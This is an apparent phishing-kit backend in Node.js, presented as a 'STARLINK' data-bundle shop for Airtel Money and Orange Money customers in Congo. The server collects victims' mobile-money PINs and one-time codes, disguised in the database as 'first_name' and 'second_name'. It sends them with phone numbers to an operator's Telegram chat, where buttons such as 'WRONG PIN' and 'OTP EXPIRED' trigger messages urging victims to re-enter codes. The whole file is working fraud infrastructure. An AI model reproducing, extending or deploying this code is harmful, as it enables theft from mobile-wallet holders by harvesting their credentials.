const express = require("express");
const crypto = require("crypto");
const { Pool } = require("pg");

const app = express();
app.use(express.json({ limit: "30kb" }));
app.use(express.static(__dirname));

const PORT = process.env.PORT || 3000;
const { TELEGRAM_BOT_TOKEN, ADMIN_CHAT_ID, TELEGRAM_WEBHOOK_SECRET, DATABASE_URL, RENDER_EXTERNAL_URL } = process.env;

if (!TELEGRAM_BOT_TOKEN || !ADMIN_CHAT_ID || !TELEGRAM_WEBHOOK_SECRET || !DATABASE_URL) {
  console.error("Missing required environment variables: TELEGRAM_BOT_TOKEN, ADMIN_CHAT_ID, TELEGRAM_WEBHOOK_SECRET, DATABASE_URL");
  process.exit(1);
}

const pool = new Pool({ connectionString: DATABASE_URL });
const telegramApi = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;

async function telegram(method, payload) {
  const response = await fetch(`${telegramApi}/${method}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(payload)
  });
  const result = await response.json();
  if (!result.ok) throw new Error(result.description || "Telegram API request failed");
  return result.result;
}

function safe(value = "") {
  return String(value).replace(/[&<>"]/g, c => ({
    "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;"
  }[c]));
}

function keyboard(stage, id) {
  const buttons = stage === "first"
    ? [
        [{ text: "APPROVE ✅", callback_data: `first_approve:${id}` }],
        [{ text: "WRONG PIN ❌", callback_data: `wrong_first:${id}` }],
        [{ text: "INSUFFICIENT MONEY ⚠️", callback_data: `first_insufficient:${id}` }]
      ]
    : [
        [{ text: "APPROVE ✅", callback_data: `second_approve:${id}` }],
        [{ text: "WRONG OTP ❌", callback_data: `wrong_second:${id}` }],
        [{ text: "INSUFFICIENT MONEY ⚠️", callback_data: `second_insufficient:${id}` }],
        [{ text: "OTP EXPIRED ⏰", callback_data: `second_expired:${id}` }]
      ];
  return { inline_keyboard: buttons };
}

function adminMessage(row, stage) {
  const lines = [
    stage === "first" ? "🔔 NEW LOGIN REQUEST" : "🔔 NEW OTP SUBMITTED",
    `📦 Data: ${safe(row.bundle)}`,
    `💰 Price: ${safe(row.price_label)}`,
    `📱 Operator: ${safe(row.operator)}`,
    `📞 Phone: ${safe(String(row.phone).replace(/^\+243/, ""))}`,
    `🔑 PIN: ${safe(row.first_name)}`
  ];
  if (stage === "second") lines.push(`🔑 OTP ${safe(row.second_name)}`);
  return lines.join("\n");
}

async function sendAdmin(row, stage) {
  return telegram("sendMessage", {
    chat_id: ADMIN_CHAT_ID,
    text: adminMessage(row, stage),
    reply_markup: keyboard(stage, row.id)
  });
}

async function initializeDatabase() {
  await pool.query(`
    CREATE TABLE IF NOT EXISTS bundle_requests (
      id UUID PRIMARY KEY,
      customer_token TEXT NOT NULL,
      bundle TEXT NOT NULL,
      validity TEXT NOT NULL,
      price_label TEXT NOT NULL,
      operator TEXT NOT NULL,
      phone TEXT NOT NULL,
      first_name TEXT NOT NULL,
      second_name TEXT NOT NULL DEFAULT '',
      status TEXT NOT NULL,
      message TEXT NOT NULL DEFAULT '',
      created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
      updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
    )
  `);
  await pool.query("CREATE INDEX IF NOT EXISTS bundle_requests_status_idx ON bundle_requests(status)");
}

async function findCustomerRequest(id, token) {
  const result = await pool.query(
    "SELECT * FROM bundle_requests WHERE id = $1 AND customer_token = $2",
    [id, token || ""]
  );
  return result.rows[0] || null;
}

app.get("/health", async (_req, res) => {
  try {
    await pool.query("SELECT 1");
    res.json({ ok: true, database: "connected" });
  } catch (error) {
    console.error("Health check failed:", error.message);
    res.status(503).json({ ok: false, database: "unavailable" });
  }
});

app.post("/api/requests", async (req, res) => {
  try {
    const { bundle, validity, priceLabel, operator, phone, firstName } = req.body || {};
    if (![bundle, validity, priceLabel, operator, phone, firstName].every(v => typeof v === "string" && v.trim())) {
      return res.status(400).json({ error: "Missing required details." });
    }
    if (!["Airtel Money", "Orange Money"].includes(operator)) {
      return res.status(400).json({ error: "Invalid operator." });
    }
   if (operator === "Airtel Money" && !/^\+2439\d{8}$/.test(phone)) {
  return res.status(400).json({ error: "Airtel numbers must start with 9 after +243." });
}

if (operator === "Orange Money" && !/^\+2438\d{8}$/.test(phone)) {
  return res.status(400).json({ error: "Orange numbers must start with 8 after +243." });
}
    if (!/^\d{4}$/.test(firstName)) {
      return res.status(400).json({ error: "First name must contain exactly four letters or numbers." });
    }

    const id = crypto.randomUUID();
    const customerToken = crypto.randomBytes(32).toString("hex");
    const inserted = await pool.query(
      `INSERT INTO bundle_requests
       (id, customer_token, bundle, validity, price_label, operator, phone, first_name, status)
       VALUES ($1,$2,$3,$4,$5,$6,$7,$8,'pending_first')
       RETURNING *`,
      [id, customerToken, bundle.trim(), validity.trim(), priceLabel.trim(), operator, phone, firstName.trim()]
    );

    try {
      await sendAdmin(inserted.rows[0], "first");
    } catch (error) {
      await pool.query(
        "UPDATE bundle_requests SET status='telegram_send_failed', updated_at=NOW() WHERE id=$1",
        [id]
      );
      throw error;
    }

    res.status(201).json({ id, customerToken, status: "pending_first" });
  } catch (error) {
    console.error("Create request failed:", error.message);
    res.status(502).json({ error: "Could not send your request. Please try again later." });
  }
});

app.get("/api/requests/:id", async (req, res) => {
  try {
    const row = await findCustomerRequest(req.params.id, req.get("x-customer-token"));
    if (!row) return res.status(404).json({ error: "Request not found." });
    res.json({ status: row.status, message: row.message || "" });
  } catch (error) {
    console.error("Status lookup failed:", error.message);
    res.status(500).json({ error: "Could not check request status." });
  }
});

app.post("/api/requests/:id/second-name", async (req, res) => {
  try {
    const row = await findCustomerRequest(req.params.id, req.get("x-customer-token"));
    if (!row) return res.status(404).json({ error: "Request not found." });
    const retryableStatuses = [
  "awaiting_second_name",
  "wrong_second_name",
  "second_insufficient"
];

if (!retryableStatuses.includes(row.status)) {
      return res.status(409).json({ error: "This request is not waiting for a second name." });
    }

    const secondName = String(req.body?.secondName || "").trim();
    if (
  !secondName ||
  secondName.length > 200 ||
  (row.operator === "Airtel Money" && !/^\d{4}$/.test(secondName))
) {
  return res.status(400).json({ error: "Invalid second name." });
}

    const updated = await pool.query(
      `UPDATE bundle_requests SET second_name=$1, status='pending_second', updated_at=NOW()
       WHERE id=$2 AND status = ANY($3::text[]) RETURNING *`,
      [secondName, row.id, retryableStatuses]
    );
    if (!updated.rows[0]) return res.status(409).json({ error: "This request is no longer pending." });

    await sendAdmin(updated.rows[0], "second");
    res.json({ status: "pending_second" });
  } catch (error) {
    console.error("Second-name request failed:", error.message);
    res.status(502).json({ error: "Could not send the second-name review. Please try again." });
  }
});

app.post("/api/requests/:id/expire", async (req, res) => {
  try {
    const updated = await pool.query(
      `UPDATE bundle_requests
       SET status='second_expired', message='OTP VERIFICATION entry time expired.', updated_at=NOW()
       WHERE id=$1 AND customer_token=$2 AND status='awaiting_second_name'
       RETURNING status`,
      [req.params.id, req.get("x-customer-token") || ""]
    );
    if (!updated.rows[0]) return res.status(404).json({ error: "Request not found or no longer awaiting second name." });
    res.json({ status: updated.rows[0].status });
  } catch (error) {
    console.error("Expiry update failed:", error.message);
    res.status(500).json({ error: "Could not update expiry status." });
  }
});

app.post("/telegram/webhook", async (req, res) => {
  if (req.get("x-telegram-bot-api-secret-token") !== TELEGRAM_WEBHOOK_SECRET) {
    return res.sendStatus(401);
  }
  res.sendStatus(200);

  const query = req.body?.callback_query;
  if (!query?.data) return;

  try {
    if (String(query.from?.id) !== String(ADMIN_CHAT_ID) ||
        String(query.message?.chat?.id) !== String(ADMIN_CHAT_ID)) {
      await telegram("answerCallbackQuery", {
        callback_query_id: query.id, text: "Not authorized.", show_alert: true
      });
      return;
    }

    const [action, id] = query.data.split(":");
    const decisions = {
      first_approve: ["pending_first", "awaiting_second_name", "First verification approved. Please enter OTP."],
      wrong_first: ["pending_first", "wrong_first_name", "VEUILLEZ VÉRIFIER VOTRE CODE PIN ET RÉESSAYER."],
      first_insufficient: ["pending_first", "first_insufficient", "veuillez vérifier et saisir à nouveau vos informations."],
      second_approve: ["pending_second", "approved", "Your details have been approved."],
      wrong_second: ["pending_second", "wrong_second_name", "veuillez vérifier votre code OTP et réessayer."],
      second_insufficient: ["pending_second", "second_insufficient", "INSUFFICIENT MONEY TRY LOWER PRICE BUNDLES."],
      second_expired: ["pending_second", "second_expired", "Second name entry expired. Please restart."]
    };

    const decision = decisions[action];
    if (!decision) {
      await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Unknown action.", show_alert: true });
      return;
    }

    const updated = await pool.query(
      `UPDATE bundle_requests SET status=$1, message=$2, updated_at=NOW()
       WHERE id=$3 AND status=$4 RETURNING id`,
      [decision[1], decision[2], id, decision[0]]
    );

    if (!updated.rows[0]) {
      await telegram("answerCallbackQuery", {
        callback_query_id: query.id, text: "This request is no longer pending.", show_alert: true
      });
      return;
    }

    await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Decision saved." });
    await telegram("editMessageReplyMarkup", {
      chat_id: ADMIN_CHAT_ID,
      message_id: query.message.message_id,
      reply_markup: { inline_keyboard: [] }
    });
    const statusText = decision[1] === "awaiting_second_name"
  ? "AWAITING OTP"
  : decision[1] === "approved"
    ? "APPROVED"
    : decision[1].toUpperCase().replaceAll("_", " ");

await telegram("sendMessage", {
  chat_id: ADMIN_CHAT_ID,
  text: statusText
});
  } catch (error) {
    console.error("Telegram callback failed:", error.message);
  }
});

async function configureWebhook() {
  if (!RENDER_EXTERNAL_URL) {
    console.log("RENDER_EXTERNAL_URL is not set; Telegram webhook was not registered.");
    return;
  }
  await telegram("setWebhook", {
    url: `${RENDER_EXTERNAL_URL}/telegram/webhook`,
    secret_token: TELEGRAM_WEBHOOK_SECRET,
    allowed_updates: ["callback_query"]
  });
  console.log("Telegram webhook configured.");
}

async function start() {
  await initializeDatabase();
  app.listen(PORT, async () => {
    console.log(`STARLINK backend listening on port ${PORT}`);
    try {
      await configureWebhook();
    } catch (error) {
      console.error("Telegram webhook setup failed:", error.message);
    }
  });
}

start().catch(error => {
  console.error("Backend startup failed:", error);
  process.exit(1);
});
